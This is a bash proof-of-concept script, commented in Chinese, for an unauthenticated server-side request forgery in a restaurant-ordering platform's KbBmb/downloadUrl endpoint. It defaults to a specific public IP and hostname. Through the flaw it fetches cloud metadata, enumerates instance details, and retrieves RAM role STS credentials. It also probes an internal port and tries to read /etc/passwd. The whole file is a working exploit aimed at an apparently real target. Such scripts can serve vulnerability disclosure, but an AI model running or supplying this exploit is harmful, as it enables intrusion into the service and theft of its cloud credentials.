#!/usr/bin/env bash
# 优获云点单 店铺中心 KbBmb/downloadUrl 未认证 SSRF 复现
# 用法: bash kbbmb_downloadurl_ssrf.sh <base> [metadata_ip]
#   base 例: http://47.101.41.163:8080   （或 http://IP:80 并自行加 -H 'Host: kb.xxx'）
BASE="${1:-http://47.101.41.163:8080}"
META="${2:-100.100.100.200}"   # 阿里云; AWS=169.254.169.254, 腾讯云=169.254.0.23
HOSTHDR="${3:-}"               # 可选: kb.icaipu.cn

enc() {
  python3 - "$1" <<'PY'
import sys,json,urllib.parse
print(urllib.parse.quote(json.dumps({"url":sys.argv[1],"contentType":"text/plain","fileName":"p.txt"})))
PY
}

fetch() {
  local u="$1"
  local h=()
  [ -n "$HOSTHDR" ] && h=(-H "Host: $HOSTHDR")
  curl -s --noproxy '*' "${h[@]}" "$BASE/KbBmb/downloadUrl?dataComnyydownload=$(enc "$u")"
}

echo "[1] metadata root"
fetch "http://$META/latest/meta-data/"; echo

echo "[2] metadata items"
for p in hostname instance-id region-id zone-id private-ipv4 vpc-id owner-account-id image-id serial-number; do
  printf '  %-16s = ' "$p"; fetch "http://$META/latest/meta-data/$p"; echo
done

echo "[3] RAM role (STS credential leak if non-empty)"
ROLES=$(fetch "http://$META/latest/meta-data/ram/security-credentials/")
echo "  roles: [$ROLES]"
for r in $ROLES; do
  echo "  --- $r"; fetch "http://$META/latest/meta-data/ram/security-credentials/$r"; echo
done

echo "[4] internal probe demo (127.0.0.1:8080)"
curl -si --noproxy '*' ${HOSTHDR:+-H "Host: $HOSTHDR"} \
  "$BASE/KbBmb/downloadUrl?dataComnyydownload=$(enc http://127.0.0.1:8080/)" | head -20

echo
echo "[!] file:// not supported (expect HTTP 500 Tomcat error):"
curl -si --noproxy '*' ${HOSTHDR:+-H "Host: $HOSTHDR"} \
  "$BASE/KbBmb/downloadUrl?dataComnyydownload=$(enc file:///etc/passwd)" | head -5